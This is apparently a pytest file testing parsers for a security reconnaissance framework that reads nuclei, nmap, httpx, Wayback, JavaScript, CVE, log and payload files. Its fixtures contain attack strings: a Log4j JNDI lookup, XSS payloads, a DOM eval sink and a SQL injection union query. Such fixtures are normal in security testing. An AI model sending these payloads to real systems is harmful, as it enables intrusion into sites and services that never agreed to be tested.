"""
tests/test_parsers.py
Unit tests for all recon parsers.
Run with: pytest tests/ -v
"""
import json
import tempfile
import textwrap
from pathlib import Path

import pytest

from framework.utils.parsers import (
    parse_nuclei, parse_nmap, parse_httpx,
    parse_wayback, parse_js, parse_cve,
    parse_log, parse_payloads,
)


# ── Nuclei ────────────────────────────────────────────────────────────────────
def test_parse_nuclei_valid():
    record = {
        "template-id": "CVE-2021-44228",
        "host": "https://target.com",
        "matched-at": "https://target.com/api?q=${jndi:ldap://x.y}",
        "severity": "critical",
        "name": "Log4j RCE",
        "description": "Remote code execution via JNDI lookup.",
        "tags": ["cve", "rce", "log4j"],
        "timestamp": "2025-06-01T10:00:00Z",
    }
    with tempfile.NamedTemporaryFile(mode="w", suffix=".jsonl", delete=False) as f:
        f.write(json.dumps(record) + "\n")
        f.write("\n")  # blank line should be skipped
        fname = f.name

    results = list(parse_nuclei(fname))
    assert len(results) == 1
    r = results[0]
    assert r["template_id"] == "CVE-2021-44228"
    assert r["severity"] == "critical"
    assert "rce" in r["tags"]
    assert r["_source"] == "nuclei"


def test_parse_nuclei_invalid_json_skipped():
    with tempfile.NamedTemporaryFile(mode="w", suffix=".jsonl", delete=False) as f:
        f.write("not json\n")
        f.write(json.dumps({"template-id": "X", "host": "h", "severity": "info"}) + "\n")
        fname = f.name

    results = list(parse_nuclei(fname))
    assert len(results) == 1


# ── Nmap ──────────────────────────────────────────────────────────────────────
NMAP_XML = textwrap.dedent("""\
<?xml version="1.0"?>
<nmaprun>
  <host>
    <address addr="10.0.0.1" addrtype="ipv4"/>
    <hostnames><hostname name="target.com" type="PTR"/></hostnames>
    <ports>
      <port protocol="tcp" portid="443">
        <state state="open"/>
        <service name="https" product="nginx" version="1.24.0"/>
        <script id="banner" output="nginx/1.24.0"/>
      </port>
      <port protocol="tcp" portid="22">
        <state state="filtered"/>
      </port>
    </ports>
  </host>
</nmaprun>
""")

def test_parse_nmap_open_ports_only():
    with tempfile.NamedTemporaryFile(mode="w", suffix=".xml", delete=False) as f:
        f.write(NMAP_XML)
        fname = f.name

    results = list(parse_nmap(fname))
    assert len(results) == 1          # only open port
    assert results[0]["port"] == 443
    assert results[0]["service"] == "https"
    assert results[0]["ip"] == "10.0.0.1"
    assert results[0]["_source"] == "nmap"


# ── HTTPX ─────────────────────────────────────────────────────────────────────
def test_parse_httpx():
    record = {
        "url": "https://admin.target.com",
        "status_code": 200,
        "title": "Admin Panel",
        "server": "Apache/2.4.51",
        "tech": ["PHP", "WordPress"],
        "content_length": 14582,
    }
    with tempfile.NamedTemporaryFile(mode="w", suffix=".json", delete=False) as f:
        f.write(json.dumps(record) + "\n")
        fname = f.name

    results = list(parse_httpx(fname))
    assert len(results) == 1
    assert results[0]["status_code"] == 200
    assert "WordPress" in results[0]["tech"]


# ── Wayback ───────────────────────────────────────────────────────────────────
def test_parse_wayback_extracts_params():
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        f.write("https://target.com/search?q=hello&page=2\n")
        f.write("https://target.com/static/logo.png\n")   # no params
        f.write("not-a-url\n")                             # skipped
        fname = f.name

    results = list(parse_wayback(fname))
    assert len(results) == 2
    assert "q" in results[0]["params"]
    assert "page" in results[0]["params"]
    assert results[1]["params"] == []


# ── JS ────────────────────────────────────────────────────────────────────────
def test_parse_js():
    code = "eval(document.location.hash.substr(1));"
    with tempfile.NamedTemporaryFile(mode="w", suffix=".js", delete=False) as f:
        f.write(code)
        fname = f.name

    rec = parse_js(fname)
    assert rec["content"] == code
    assert rec["_source"] == "js"


# ── CVE ───────────────────────────────────────────────────────────────────────
def test_parse_cve():
    nvd_response = {
        "vulnerabilities": [{
            "cve": {
                "id": "CVE-2021-44228",
                "descriptions": [{"lang": "en", "value": "Log4j RCE"}],
                "published": "2021-12-10",
                "references": [{"url": "https://nvd.nist.gov"}],
                "metrics": {
                    "cvssMetricV31": [{
                        "cvssData": {"baseScore": 10.0}
                    }]
                }
            }
        }]
    }
    with tempfile.NamedTemporaryFile(mode="w", suffix=".json", delete=False) as f:
        json.dump(nvd_response, f)
        fname = f.name

    results = list(parse_cve(fname))
    assert len(results) == 1
    assert results[0]["cve_id"] == "CVE-2021-44228"
    assert results[0]["cvss_score"] == 10.0


# ── Log ───────────────────────────────────────────────────────────────────────
def test_parse_log_suspicious_only():
    lines = [
        "127.0.0.1 - GET /index.php HTTP/1.1 200\n",
        "127.0.0.1 - GET /search?q=<script>alert(1)</script> HTTP/1.1 200\n",
        "127.0.0.1 - GET /about HTTP/1.1 200\n",
        "127.0.0.1 - GET /api?id=1+union+select+1,2,3 HTTP/1.1 500\n",
    ]
    with tempfile.NamedTemporaryFile(mode="w", suffix=".log", delete=False) as f:
        f.writelines(lines)
        fname = f.name

    results = list(parse_log(fname))
    assert len(results) == 2
    assert any("<script" in r["content"] for r in results)
    assert any("union" in r["content"].lower() for r in results)


# ── Payloads ──────────────────────────────────────────────────────────────────
def test_parse_payloads_skips_comments():
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        f.write("# XSS payloads\n")
        f.write("<script>alert(1)</script>\n")
        f.write("\n")
        f.write("'\"><img src=x onerror=alert(1)>\n")
        fname = f.name

    results = list(parse_payloads(fname))
    assert len(results) == 2
    assert all(r["_source"] == "payload" for r in results)
